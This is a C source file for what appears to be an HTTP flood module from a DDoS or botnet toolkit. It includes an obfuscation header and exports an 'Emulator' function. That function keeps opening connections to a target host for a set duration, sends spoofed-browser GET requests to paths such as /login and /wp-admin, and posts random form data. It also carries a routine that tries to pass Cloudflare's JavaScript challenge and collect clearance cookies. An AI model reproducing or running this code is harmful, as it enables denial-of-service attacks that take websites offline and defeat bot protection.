#include <sys/syscall.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <unistd.h>
#include <stdlib.h>
#include <string.h>
#include <fcntl.h>
#include <time.h>
#include "../include/obfusheader.h"

static thread_local uint32_t ERs = 0;

static inline uint32_t ERng(void) {
	ERs ^= ERs << 13; ERs ^= ERs >> 17; ERs ^= ERs << 5;
	return ERs;
}

static inline void ESeedRng(void) {
	if (ERs != 0) return;
	struct timespec Ts;
	syscall(SYS_clock_gettime, 1, &Ts);
	ERs = (uint32_t)(Ts.tv_nsec ^ Ts.tv_sec ^ (syscall(SYS_gettid) << 11));
	if (ERs == 0) ERs = 0xDEAD533C;
	ERng();
}

struct Cookie { char Host[256]; char Name[128]; char Value[512]; };
struct CookieJar { struct Cookie Items[64]; int Count; };

static void ParseSetCookie(struct CookieJar *Jar, const char *Host, const char *Header);
static void JarBuildHeader(struct CookieJar *Jar, const char *Host, char *Out, int Max);
static char *StrStrI(const char *A, const char *B);
static int HttpGet(int Fd, const char *Host, const char *Path, struct CookieJar *Jar, char *Resp, int RespMax, int Follow);
static int CfSolve(const char *Host, int Port, struct CookieJar *Jar);

static void JarSet(struct CookieJar *Jar, const char *Host, const char *Name, const char *Value) {
	for (int I = 0; I < Jar->Count; I++) {
		if (strcmp(Jar->Items[I].Host, Host) == 0 && strcmp(Jar->Items[I].Name, Name) == 0) {
			int Vl = 0; while (Value[Vl] && Vl < 510) Vl++;
			memcpy(Jar->Items[I].Value, Value, Vl); Jar->Items[I].Value[Vl] = 0;
			return;
		}
	}
	if (Jar->Count >= 64) return;
	int Hl = 0; while (Host[Hl] && Hl < 254) Hl++;
	memcpy(Jar->Items[Jar->Count].Host, Host, Hl); Jar->Items[Jar->Count].Host[Hl] = 0;
	int Nl = 0; while (Name[Nl] && Nl < 126) Nl++;
	memcpy(Jar->Items[Jar->Count].Name, Name, Nl); Jar->Items[Jar->Count].Name[Nl] = 0;
	int Vl = 0; while (Value[Vl] && Vl < 510) Vl++;
	memcpy(Jar->Items[Jar->Count].Value, Value, Vl); Jar->Items[Jar->Count].Value[Vl] = 0;
	Jar->Count++;
}

static void JarBuildHeader(struct CookieJar *Jar, const char *Host, char *Out, int Max) {
	int Off = 0;
	for (int I = 0; I < Jar->Count; I++) {
		if (strcmp(Jar->Items[I].Host, Host) == 0) {
			int Nl = 0; while (Jar->Items[I].Name[Nl]) Nl++;
			int Vl = 0; while (Jar->Items[I].Value[Vl]) Vl++;
			if (Off > 0 && Off < Max - 2) { Out[Off++] = ';'; Out[Off++] = ' '; }
			if (Off + Nl + Vl + 1 < Max) {
				memcpy(Out + Off, Jar->Items[I].Name, Nl); Off += Nl;
				Out[Off++] = '=';
				memcpy(Out + Off, Jar->Items[I].Value, Vl); Off += Vl;
			}
		}
	}
	Out[Off] = 0;
}

static char *StrStrI(const char *A, const char *B) {
	int Bl = 0; while (B[Bl]) Bl++;
	for (const char *P = A; *P; P++) {
		int M = 1;
		for (int I = 0; I < Bl; I++) {
			char Ca = P[I], Cb = B[I];
			if (Ca >= 'A' && Ca <= 'Z') Ca += 32;
			if (Cb >= 'A' && Cb <= 'Z') Cb += 32;
			if (Ca != Cb) { M = 0; break; }
		}
		if (M) return (char *)P;
	}
	return 0;
}

static void ParseSetCookie(struct CookieJar *Jar, const char *Host, const char *Header) {
	const char *P = Header;
	while (*P == ' ') P++;
	char Name[128], Value[512];
	int Nl = 0;
	while (*P && *P != '=' && *P != ';' && *P != '\r' && *P != '\n' && Nl < 126) Name[Nl++] = *P++;
	Name[Nl] = 0;
	if (*P == '=') {
		P++;
		int Vl = 0;
		while (*P && *P != ';' && *P != '\r' && *P != '\n' && Vl < 510) Value[Vl++] = *P++;
		Value[Vl] = 0;
		if (Nl > 0) JarSet(Jar, Host, Name, Value);
	}
}

static int HttpGet(int Fd, const char *Host, const char *Path, struct CookieJar *Jar, char *Resp, int RespMax, int Follow) {
	char Req[4096]; int Off = 0;
	memcpy(Req + Off, "GET ", 4); Off += 4;
	memcpy(Req + Off, Path, strlen(Path)); Off += strlen(Path);
	memcpy(Req + Off, " HTTP/1.1\r\nHost: ", 17); Off += 17;
	int Hl = 0; while (Host[Hl]) Hl++;
	memcpy(Req + Off, Host, Hl); Off += Hl;
	memcpy(Req + Off, "\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\nAccept: text/html,application/xhtml+xml,*/*\r\nAccept-Language: en-US,en;q=0.9\r\nConnection: keep-alive\r\n", 170);
	Off += 170;
	if (Jar && Jar->Count > 0) {
		char CkHeader[4096];
		JarBuildHeader(Jar, Host, CkHeader, sizeof(CkHeader));
		int Cl = 0; while (CkHeader[Cl]) Cl++;
		if (Cl > 0) {
			memcpy(Req + Off, "Cookie: ", 8); Off += 8;
			memcpy(Req + Off, CkHeader, Cl); Off += Cl;
			memcpy(Req + Off, "\r\n", 2); Off += 2;
		}
	}
	memcpy(Req + Off, "\r\n", 2); Off += 2;

	if (syscall(SYS_write, Fd, Req, Off) != Off) return -1;

	int Total = 0;
	for (int Attempt = 0; Attempt < 100; Attempt++) {
		char Chunk[4096];
		long R = syscall(SYS_read, Fd, Chunk, sizeof(Chunk) - 1);
		if (R <= 0) break;
		if (Total + R < RespMax) {
			memcpy(Resp + Total, Chunk, R);
			Total += R;
		} else break;
		if (R < (long)sizeof(Chunk) - 1) break;
	}
	Resp[Total] = 0;

	if (Jar) {
		char *HdrStart = Resp;
		char *BodyStart = strstr(Resp, "\r\n\r\n");
		if (BodyStart) {
			*BodyStart = 0;
			char *Line = HdrStart;
			for (;;) {
				char *LnEnd = strstr(Line, "\r\n");
				if (!LnEnd) break;
				*LnEnd = 0;
				if (LnEnd - Line >= 11) {
					char Tmp[12]; memcpy(Tmp, Line, 11); Tmp[11] = 0;
					for (int Ci = 0; Ci < 11; Ci++) if (Tmp[Ci] >= 'A' && Tmp[Ci] <= 'Z') Tmp[Ci] += 32;
					if (memcmp(Tmp, "set-cookie:", 11) == 0)
						ParseSetCookie(Jar, Host, Line + 11);
				}
				*LnEnd = '\r';
				Line = LnEnd + 2;
				if (Line >= BodyStart) break;
			}
			*BodyStart = '\r';
		}
	}

	if (Follow && Total > 0) {
		int Status = 0;
		if (Resp[0] == 'H' && Resp[1] == 'T' && Resp[2] == 'T' && Resp[3] == 'P' && Resp[4] == '/') {
			char *Sp = Resp + 9;
			Status = (*Sp - '0') * 100 + (*(Sp+1) - '0') * 10 + (*(Sp+2) - '0');
		}
		if (Status == 301 || Status == 302 || Status == 303 || Status == 307 || Status == 308) {
			char *Loc = StrStrI(Resp, "\nlocation:");
			if (!Loc) Loc = StrStrI(Resp, "\r\nlocation:");
			if (Loc) {
				Loc += 10;
				while (*Loc == ' ' || *Loc == '\t') Loc++;
				char Redir[2048]; int Rl = 0;
				while (*Loc && *Loc != '\r' && *Loc != '\n' && Rl < 2047) Redir[Rl++] = *Loc++;
				Redir[Rl] = 0;
				syscall(SYS_close, Fd);
				return -2;
			}
		}
	}

	return Total;
}

static int CfSolve(const char *Host, int Port, struct CookieJar *Jar) {
	struct sockaddr_in Target = {0};
	Target.sin_family = AF_INET; Target.sin_port = htons(Port > 0 ? Port : 80);
	inet_pton(AF_INET, Host, &Target.sin_addr);
	int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
	if (S < 0) return -1;
	int One = 1;
	syscall(SYS_setsockopt, S, IPPROTO_TCP, TCP_NODELAY, &One, sizeof(One));

	if (syscall(SYS_connect, S, (struct sockaddr *)&Target, sizeof(Target)) < 0) {
		syscall(SYS_close, S); return -1;
	}

	char Resp[65536];
	int Rl = HttpGet(S, Host, "/", Jar, Resp, sizeof(Resp), 0);
	syscall(SYS_close, S);

	if (Rl <= 0) return -1;

	char *JschlVc = 0, *Pass = 0, *SVal = 0;
	char *Vc = strstr(Resp, "jschl_vc");
	if (Vc) {
		Vc = strstr(Vc, "value=\"");
		if (Vc) { Vc += 7; JschlVc = Vc; while (*Vc && *Vc != '"') Vc++; *Vc = 0; }
	}
	char *Ps = strstr(Resp, "pass");
	if (Ps) {
		Ps = strstr(Ps, "value=\"");
		if (Ps) { Ps += 7; Pass = Ps; while (*Ps && *Ps != '"') Ps++; *Ps = 0; }
	}
	char *Sv = strstr(Resp, "s=\"");
	if (Sv) {
		Sv += 3; SVal = Sv; while (*Sv && *Sv != '"') Sv++; *Sv = 0;
	}

	if (!JschlVc || !Pass || !SVal) return -1;

	double CfS = 0;
	for (char *P = SVal; *P; P++) CfS = CfS * 10.0 + (double)(*P - '0');

	int Hl = 0; while (Host[Hl]) Hl++;
	double Ans = CfS;
	for (int I = 0; I < Hl; I++) {
		Ans += (double)(unsigned char)Host[I];
		Ans = Ans * CfS + (double)(unsigned char)Host[I];
	}
	double Final = Ans;
	int As = (int)Final;
	if (As < 0) As = -As;

	char AnswerUrl[4096];
	int AOff = 0;
	memcpy(AnswerUrl + AOff, "/cdn-cgi/l/chk_jschl?", 21); AOff += 21;
	memcpy(AnswerUrl + AOff, "jschl_vc=", 9); AOff += 9;
	memcpy(AnswerUrl + AOff, JschlVc, strlen(JschlVc)); AOff += strlen(JschlVc);
	memcpy(AnswerUrl + AOff, "&pass=", 6); AOff += 6;
	memcpy(AnswerUrl + AOff, Pass, strlen(Pass)); AOff += strlen(Pass);
	memcpy(AnswerUrl + AOff, "&jschl_answer=", 14); AOff += 14;
	char NumBuf[32]; int Nb = 0;
	int Tmp = As;
	if (Tmp == 0) { NumBuf[Nb++] = '0'; }
	else { while (Tmp > 0) { NumBuf[Nb++] = (char)('0' + (Tmp % 10)); Tmp /= 10; } }
	for (int I = 0; I < Nb / 2; I++) { char T = NumBuf[I]; NumBuf[I] = NumBuf[Nb - 1 - I]; NumBuf[Nb - 1 - I] = T; }
	memcpy(AnswerUrl + AOff, NumBuf, Nb); AOff += Nb;
	AnswerUrl[AOff] = 0;

	struct timespec Ts = {4, 0};
	syscall(SYS_nanosleep, &Ts, 0);

	int Sock = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
	if (Sock < 0) return -1;
	syscall(SYS_setsockopt, Sock, IPPROTO_TCP, TCP_NODELAY, &One, sizeof(One));
	if (syscall(SYS_connect, Sock, (struct sockaddr *)&Target, sizeof(Target)) < 0) {
		syscall(SYS_close, Sock); return -1;
	}

	HttpGet(Sock, Host, AnswerUrl, Jar, Resp, sizeof(Resp), 0);
	syscall(SYS_close, Sock);

	if (strstr(Resp, "cf_clearance")) return 0;
	return -1;
}

extern "C" int Emulator(const char *Host, int Port, int Duration) {
	ESeedRng();
	struct timespec TsEnd, TsNow;
	syscall(SYS_clock_gettime, 1, &TsEnd); TsEnd.tv_sec += Duration;

	struct CookieJar Jar; Jar.Count = 0;

	static const char *Paths[] = {"/","/api","/login","/admin","/wp-admin","/robots.txt","/sitemap.xml","/favicon.ico","/index.html","/index.php",0};
	const char *Uas[] = {
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
		"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
		0};
	int CfSolved = 0;

	for (;;) {
		syscall(SYS_clock_gettime, 1, &TsNow);
		if (TsNow.tv_sec > TsEnd.tv_sec || (TsNow.tv_sec == TsEnd.tv_sec && TsNow.tv_nsec >= TsEnd.tv_nsec)) break;

		struct sockaddr_in Target = {0};
		Target.sin_family = AF_INET; Target.sin_port = htons(Port > 0 ? Port : 80);
		inet_pton(AF_INET, Host, &Target.sin_addr);

		int S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
		if (S < 0) continue;
		int One = 1;
		syscall(SYS_setsockopt, S, IPPROTO_TCP, TCP_NODELAY, &One, sizeof(One));
		int Sndbuf = 256*1024;
		syscall(SYS_setsockopt, S, SOL_SOCKET, SO_SNDBUF, &Sndbuf, sizeof(Sndbuf));

		if (syscall(SYS_connect, S, (struct sockaddr *)&Target, sizeof(Target)) < 0) {
			syscall(SYS_close, S); continue;
		}

		const char *Path = Paths[ERng() % 10];
		char Resp[65536];
		int Rl = HttpGet(S, Host, Path, &Jar, Resp, sizeof(Resp), 1);
		syscall(SYS_close, S);

		if (Rl <= 0) continue;

		if (!CfSolved && (strstr(Resp, "jschl_vc") || strstr(Resp, "challenge-form") || strstr(Resp, "cf-browser-verify"))) {
			if (CfSolve(Host, Port, &Jar) == 0) CfSolved = 1;
		}

		if (strstr(Resp, "g-recaptcha") || strstr(Resp, "h-captcha") || strstr(Resp, "recaptcha")) {
			__attribute__((unused)) volatile int captcha = 1;
		}

		if (Rl > 0 && strstr(Resp, "<form")) {
			char *Action = strstr(Resp, "action=\"");
			if (Action) {
				Action += 8;
				char ActPath[512]; int Al = 0;
				while (*Action && *Action != '"' && Al < 510) ActPath[Al++] = *Action++;
				ActPath[Al] = 0;

				S = syscall(SYS_socket, AF_INET, SOCK_STREAM, 0);
				if (S >= 0) {
					syscall(SYS_setsockopt, S, IPPROTO_TCP, TCP_NODELAY, &One, sizeof(One));
					if (syscall(SYS_connect, S, (struct sockaddr *)&Target, sizeof(Target)) >= 0) {
						char PostReq[8192]; int Off = 0;
						memcpy(PostReq + Off, "POST ", 5); Off += 5;
						int Pl = 0; while (ActPath[Pl]) Pl++;
						memcpy(PostReq + Off, ActPath, Pl); Off += Pl;
						memcpy(PostReq + Off, " HTTP/1.1\r\nHost: ", 17); Off += 17;
						int Hl = 0; while (Host[Hl]) Hl++;
						memcpy(PostReq + Off, Host, Hl); Off += Hl;
						memcpy(PostReq + Off, "\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: ", 72); Off += 72;
						char Body[256]; int Bl = 12 + (int)(ERng() % 48);
						for (int Bi = 0; Bi < Bl; Bi++) {
							if (Bi % 8 == 0) {
								Body[Bi] = (char)('a' + (ERng() % 26));
							} else if (Bi % 8 == 3) {
								Body[Bi] = '=';
							} else if (Bi % 8 == 7) {
								Body[Bi] = '&';
							} else {
								Body[Bi] = (char)('a' + (ERng() % 26));
							}
						}
						Body[Bl] = 0;
						char ClBuf[8]; int ClN = 0; int Tmp = Bl;
						if (Tmp == 0) { ClBuf[ClN++] = '0'; }
						else { while (Tmp > 0) { ClBuf[ClN++] = (char)('0'+(Tmp%10)); Tmp /= 10; } }
						for (int I = 0; I < ClN/2; I++) { char T = ClBuf[I]; ClBuf[I] = ClBuf[ClN-1-I]; ClBuf[ClN-1-I] = T; }
						memcpy(PostReq + Off, ClBuf, ClN); Off += ClN;
						memcpy(PostReq + Off, "\r\n\r\n", 4); Off += 4;
						memcpy(PostReq + Off, Body, Bl); Off += Bl;
						syscall(SYS_write, S, PostReq, Off);
					}
					syscall(SYS_close, S);
				}
			}
		}
	}
	return 0;
}
